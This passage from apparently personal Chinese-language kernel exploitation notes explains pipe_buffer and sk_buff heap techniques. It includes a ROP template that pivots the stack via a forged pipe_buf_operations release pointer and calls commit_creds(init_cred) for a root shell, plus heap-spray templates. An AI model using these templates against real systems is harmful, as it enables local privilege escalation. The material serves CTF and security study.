	if (ret < 0)
		goto out_revert_acct;

	return pipe->max_usage * PAGE_SIZE;

out_revert_acct:
	(void) account_pipe_buffers(pipe->user, nr_slots, pipe->nr_accounted);
	return ret;
}

````

````c
int pipe_resize_ring(struct pipe_inode_info *pipe, unsigned int nr_slots)
{
	struct pipe_buffer *bufs;
	unsigned int head, tail, mask, n;

	/* nr_slots larger than limits of pipe->{head,tail} */
	if (unlikely(nr_slots > (pipe_index_t)-1u))
		return -EINVAL;

	bufs = kcalloc(nr_slots, sizeof(*bufs),
		       GFP_KERNEL_ACCOUNT | __GFP_NOWARN);
	if (unlikely(!bufs))
		return -ENOMEM;

	//...
}
````

因此可以通过控制 `pipe_bufs` 的个数来控制申请的大小，从而实现任意大小 object 的申请





### ④ 劫持执行流

当释放 pipe 的两端时，会触发如下调用链：

````scss
pipe_release()
    put_pipe_info()
        free_pipe_info()
            pipe_buf_release()
                pipe_buffer->pipe_buf_operations->release() 
````

````c
struct pipe_buf_operations {

	int (*confirm)(struct pipe_inode_info *, struct pipe_buffer *);

	void (*release)(struct pipe_inode_info *, struct pipe_buffer *);

	bool (*try_steal)(struct pipe_inode_info *, struct pipe_buffer *);

	bool (*get)(struct pipe_inode_info *, struct pipe_buffer *);
};
````



而当我们可以修改 `pipe_buffer` 结构体时，可以将

`pipe_buffer->pipe_buf_operation` 指向 我们伪造的 fake_operation



而要触发我们伪造的 fake_function 时，此时 `rsi` 指向当前 pipe_buffer



所以可以找到 gadget 类似于：`push rsi; pop rsp`

(__mmu_interval_notifier_insert+62: pop rsi ; pop rsp; pop 4 vals; ret)

![image-20260422221059862](E:\PWN\knowledge\assets\image-20260422221059862.png)



劫持模板：

````c
    uint64_t buf[0x100];
	buf[0] = page_addr;
    buf[1] = 0xffffffff812dbede + kbase_offset;//__mmu_interval_notifier_insert+62 :pop rsi ; pop rsp; pop 4 vals; ret
    buf[2] = vuln_addr;//vuln_addr = pipe_buffer_addr
    buf[3] = 0x10 ;

    int rop_idx = 4;
    buf[rop_idx++] = POP_RDI_RET + kbase_offset;//start
    buf[rop_idx++] = INIT_CRED + kbase_offset;
    buf[rop_idx++] = COMMIT_CREDS + kbase_offset;
    buf[rop_idx++] = SWAPGS_RESTORE_REGS_AND_RETURN_TO_USERMODE + 0x16 + kbase_offset;
    buf[rop_idx++] = "a1tea1te";
    buf[rop_idx++] = "a1tea1te";
    buf[rop_idx++] = get_root_shell;
    buf[rop_idx++] = user_cs;
    buf[rop_idx++] = user_rflags;
    buf[rop_idx++] = user_sp;
    buf[rop_idx++] = user_ss;
````





### ⑤调用模板

````c
#include <unistd.h>

int pipe_fds[0x100][2]
    
//创建管道
    for(int i = 0 ; i<=0x100; i++){
        pipe(pipe_fds[i]);
    }

//释放管道
    for(int i = 0 ; i<=0x100; i++){
        close(pipe_fds[i]);
    }	

//分配任意大小的object，申请的大小是 (size>>12) * 0x40
#include <fcntl.h>
fcntl(pipe_fds[target_id][1], F_SETPIPE_SZ, 0x1000 * 64)
````





# 0x04 sk_buff



## ①分配

`__alloc_skb`



## ②释放

`kfree_skb`

## 调用模板

````c
#define SOCKET_NUM 8
#define SK_BUFF_NUM 128

/**
 * socket's definition should be like:
 * int sk_sockets[SOCKET_NUM][2];
 */

int init_socket_array(int sk_socket[SOCKET_NUM][2])
{
    /* socket pairs to spray sk_buff */
    for (int i = 0; i < SOCKET_NUM; i++) {
        if (socketpair(AF_UNIX, SOCK_STREAM, 0, sk_socket[i]) < 0) {
            printf("[x] failed to create no.%d socket pair!\n", i);
            return -1;
        }
    }

    return 0;
}

int spray_sk_buff(int sk_socket[SOCKET_NUM][2], void *buf, size_t size)
{
    for (int i = 0; i < SOCKET_NUM; i++) {
        for (int j = 0; j < SK_BUFF_NUM; j++) {
            if (write(sk_socket[i][0], buf, size) < 0) {
                printf("[x] failed to spray %d sk_buff for %d socket!", j, i);
                return -1;
            }
        }
    }

    return 0;
}

int free_sk_buff(int sk_socket[SOCKET_NUM][2], void *buf, size_t size)
{
    for (int i = 0; i < SOCKET_NUM; i++) {
        for (int j = 0; j < SK_BUFF_NUM; j++) {
            if (read(sk_socket[i][1], buf, size) < 0) {
                puts("[x] failed to received sk_buff!");
                return -1;
            }
        }
    }

    return 0;
}
````



